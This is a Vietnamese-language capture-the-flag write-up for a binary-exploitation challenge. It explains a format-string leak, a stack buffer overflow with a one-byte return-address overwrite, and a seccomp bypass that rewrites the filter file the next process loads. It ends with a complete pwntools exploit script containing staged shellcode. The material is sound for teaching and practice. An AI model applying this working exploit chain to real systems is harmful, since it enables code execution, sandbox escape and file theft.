# Write Up: Breaking Arena

## 1. Phân tích ban đầu (Reconnaissance)
Kiểm tra file binary bằng công cụ file và checksec, ta nhận thấy đây là file thực thi 64-bit ELF trên Linux. Các cơ chế bảo vệ bao gồm:
- PIE (Position Independent Executable): Bật. Địa chỉ bộ nhớ sẽ thay đổi mỗi lần chạy.
- Stack: Executable (Có thể thực thi mã máy trực tiếp trên ngăn xếp).
- Canary: Không có. Điều này cho phép ta ghi đè ngăn xếp (Buffer Overflow) dễ dàng.

Phân tích mã nguồn dịch ngược (Decompiled C) và mã máy bằng objdump, chương trình có luồng thực thi chính như sau:
Trong hàm main, chương trình thiết lập Seccomp Sandbox bằng cách đọc các con số từ file filter.txt trên ổ cứng. Mỗi con số tương ứng với một Syscall được phép thực thi.
Sau khi thiết lập xong Seccomp, chương trình gọi hàm vuln.
Trong hàm vuln, chương trình khai báo một mảng buf kích thước 64 bytes (rbp-0x40).
Chương trình đọc tối đa 96 bytes (0x60) từ người dùng vào buf bằng syscall read.
Chương trình in ra buf bằng hàm printf(buf) (không có chuỗi định dạng %s).

## 2. Phát hiện lỗ hổng (Vulnerabilities)
Từ hàm vuln, ta thấy ngay hai lỗ hổng kinh điển:
- Format String: Việc gọi printf(buf) cho phép ta truyền các định dạng như %p để rò rỉ (leak) địa chỉ bộ nhớ từ stack.
- Buffer Overflow: Biến buf chỉ chứa được 64 bytes, nhưng lệnh read cho nhập tới 96 bytes. Do không có Canary, ta có dư 32 bytes để ghi đè Saved RBP và Return Address (RIP) của hàm vuln.

Tuy nhiên, rào cản lớn nhất của bài này không nằm ở hai lỗ hổng trên, mà nằm ở hệ thống Sandbox.

## 3. Phân tích bẫy Seccomp (The Sandbox Trap)
Dựa vào file filter.txt ban đầu, danh sách các syscall được phép bao gồm: 1 (write), 2 (open), 60 (exit), 231 (exit_group), 262 (newfstatat).
Ngoài ra, trong hàm main, tác giả cố tình code cứng một luật cho phép syscall 0 (read), nhưng đi kèm với điều kiện: chỉ được read từ File Descriptor bằng 0 (tức là Standard Input - Bàn phím).

Điều này dẫn đến các giới hạn cực kỳ khắt khe:
- Không thể gọi shell (execve - 59 bị cấm).
- Không thể đọc file theo cách thông thường: Nếu ta open file flag, hệ điều hành sẽ cấp cho file đó một File Descriptor mới (ví dụ fd = 3). Khi ta dùng read(3) để đọc file, chương trình sẽ bị hệ điều hành tiêu diệt ngay lập tức vì luật Seccomp chỉ cho phép read(0).

Theo gợi ý của tác giả, file flag nằm ở thư mục gốc (/) và có tên được tạo ngẫu nhiên rất dài. Ta không thể dùng lệnh ls, cũng không có getdents64 để liệt kê thư mục. Bài toán dường như đi vào bế tắc.

## 4. Điểm yếu logic (The Loophole)
Nếu để ý kỹ, chương trình khởi tạo Seccomp bằng cách đọc file filter.txt mỗi khi bắt đầu một tiến trình mới.
Đồng thời, trong danh sách syscall hiện tại, ta được phép dùng open và write. 

Từ đây, ý tưởng khai thác mở ra: Ta sẽ tự viết lại luật chơi.
Ta sẽ dùng shellcode để mở file filter.txt với quyền ghi, sau đó ghi đè nội dung file này bằng một danh sách các syscall quyền lực hơn (ví dụ: thêm getdents64 để quét thư mục, thêm writev hoặc sendfile để in file). 
Sau khi ghi xong, ta đóng kết nối. Ở lần kết nối tiếp theo, tiến trình mới trên server sẽ đọc file filter.txt (đã bị ta sửa) và nạp luật Seccomp mới. Khi đó, server đã hoàn toàn mở cửa.

## 5. Các bước khai thác thực tế (Exploitation)

Bước 1: Leak địa chỉ và tạo vòng lặp (Partial Overwrite)
Vì PIE xáo trộn địa chỉ, ta không biết shellcode trên stack nằm ở đâu. Lợi dụng lỗ hổng Format String, ta gửi chuỗi %1$p. Thanh ghi rsi lúc này vẫn đang lưu địa chỉ của biến buf (từ lệnh read trước đó), nên ta sẽ lấy được chính xác địa chỉ nơi chứa shellcode.

Đồng thời, để tiếp tục nhập shellcode mà không làm sập chương trình, ta cần quay lại vòng lặp. Ta dùng lỗi tràn bộ đệm ghi đè đúng 1 byte cuối cùng của Return Address thành byte \xa7. Byte này trỏ thẳng về lệnh call vuln bên trong hàm main. Kỹ thuật 1-byte overwrite này giúp ta chiến thắng PIE với tỷ lệ thành công 100%.

Bước 2: Nạp Shellcode hai giai đoạn
Vì không gian 96 bytes là quá nhỏ để chứa các shellcode phức tạp, ta dùng kỹ thuật Stager. 
Trong lần nhập tiếp theo, ta gửi một đoạn mã Assembly cực ngắn (khoảng 15 bytes) chỉ làm nhiệm vụ gọi lại lệnh read để đọc thêm dữ liệu không giới hạn vào chính vị trí hiện tại trên stack, sau đó nhảy trực tiếp (jmp rsp) vào phần dữ liệu vừa đọc.

Bước 3: Ghi đè file cấu hình (Phase 1)
Ta truyền vào đoạn shellcode thực hiện các lệnh sau:
- open("./filter.txt", O_WRONLY | O_TRUNC)
- write(fd, "2\n1\n257\n217\n20\n40\n0\n60\n", 23) (Thêm các syscall 257: openat, 217: getdents64, 40: sendfile)
- exit(0)
Ghi chú: Lệnh exit(0) cực kỳ quan trọng để tắt tiến trình một cách gọn gàng, giải phóng slot kết nối mạng cho xinetd. Nếu dùng vòng lặp vô hạn ở đây, server sẽ bị treo và không cho phép kết nối lần 2.

Bước 4: Quét thư mục gốc (Phase 2)
Sau khi ngắt kết nối, ta chạy lại kịch bản Bước 1 và 2 để vào lại bộ nhớ. Lúc này Seccomp đã cập nhật. Ta gửi shellcode mới:
- openat(-100, "/", O_RDONLY)
- getdents64(fd, buf, 0x1000)
- writev(1, iov, 1) (Lưu ý phải dùng writev thay vì write thông thường do dữ liệu của getdents64 chứa các ký tự null làm nhiễu).
Kết quả trả về trên màn hình sẽ liệt kê toàn bộ cấu trúc thư mục root, để lộ ra tên file flag (ví dụ: flagm5eJllzNN3E3DIBAmwuiWWDyWcqnsOpGz3pannFU.txt).

Bước 5: Lấy Flag (Phase 3)
Đã có tên file trong tay, ta tiếp tục gửi đoạn shellcode cuối cùng:
- openat(-100, "flagm5...", O_RDONLY)
- sendfile(1, fd, 0, 4096)
Lệnh sendfile sẽ đọc trực tiếp nội dung từ file descriptor của cờ và đẩy thẳng ra cổng stdout (màn hình) mà không cần đi qua lệnh read bị hạn chế.

## 6. Mã nguồn khai thác toàn vẹn (Full Exploit Script)

Dưới đây là đoạn mã Python hoàn chỉnh tóm tắt quy trình khai thác. Tùy thuộc vào giai đoạn, ta sẽ thay đổi payload truyền vào.

```python
from pwn import *
import re

context.arch = 'amd64'

HOST = '10.42.77.10'
PORT = 1337

def execute_shellcode(payload_stage2):
    p = remote(HOST, PORT)
    
    # 1. Leak địa chỉ buf và ghi đè 1 byte (Partial Overwrite) để lặp lại vuln
    leak_payload = b"%1$p.A".ljust(72, b"a") + b"\xa7"
    p.sendafter(b"move: ", leak_payload)
    
    p.recvuntil(b"0x")
    buffer_addr = int(p.recvuntil(b".A")[:-2], 16)
    p.recvuntil(b"move: ")
    
    # 2. Gửi Stager (Loader) để mở rộng không gian shellcode
    stager = asm("""
        xor edi, edi
        mov rsi, rsp
        xor edx, edx
        mov dh, 0x10
        xor eax, eax
        syscall
        jmp rsp
    """)
    payload = stager.ljust(72, b"\x90") + p64(buffer_addr)
    p.send(payload.ljust(96, b"\x90"))
    
    # 3. Gửi Shellcode thực thi nhiệm vụ chính
    sleep(0.5)
    p.send(b"\x90" * 32 + payload_stage2)
    return p

# Kịch bản 1: Hack file filter.txt
# (Chỉ cần chạy 1 lần duy nhất cho đến khi server bị reset)
hack_filter = asm("""
    lea rdi, [rip + filename]
    mov rsi, 0x201
    xor rdx, rdx
    mov rax, 2
    syscall
    
    mov rdi, rax
    lea rsi, [rip + rules]
    mov rdx, 23
    mov rax, 1
    syscall
    
    xor rdi, rdi
    mov rax, 60
    syscall

filename:
    .asciz "./filter.txt"
rules:
    .ascii "2\\n1\\n257\\n217\\n20\\n40\\n0\\n60\\n"
""")

# Kịch bản 2: Quét tên file flag từ /
dump_dir = asm("""
    mov rdi, -100
    lea rsi, [rip + slash]
    mov rdx, 0x10000
    mov rax, 257
    syscall
    
    mov r12, rax
    sub rsp, 0x1000
    mov rsi, rsp
    mov rdi, r12
    mov rdx, 0x1000
    mov rax, 217
    syscall

    push rax
    push rsi
    mov rsi, rsp
    mov rdi, 1
    mov rdx, 1
    mov rax, 20
    syscall

inf_loop:
    jmp inf_loop
slash:
    .asciz "/"
""")

# Kịch bản 3: In nội dung file
flag_filename = "flagm5eJllzNN3E3DIBAmwuiWWDyWcqnsOpGz3pannFU.txt"
read_flag = asm(f"""
    mov rdi, -100
    lea rsi, [rip + flagname]
    xor rdx, rdx
    mov rax, 257
    syscall

    mov rsi, rax
    mov rdi, 1
    xor rdx, rdx
    mov r10, 0x1000
    mov rax, 40
    syscall

    xor rdi, rdi
    mov rax, 60
    syscall
flagname:
    .asciz "{flag_filename}"
""")

# Thực thi Kịch bản 3 để lấy cờ
p = execute_shellcode(read_flag)
print(p.recvall(timeout=3).decode('utf-8', 'ignore'))
```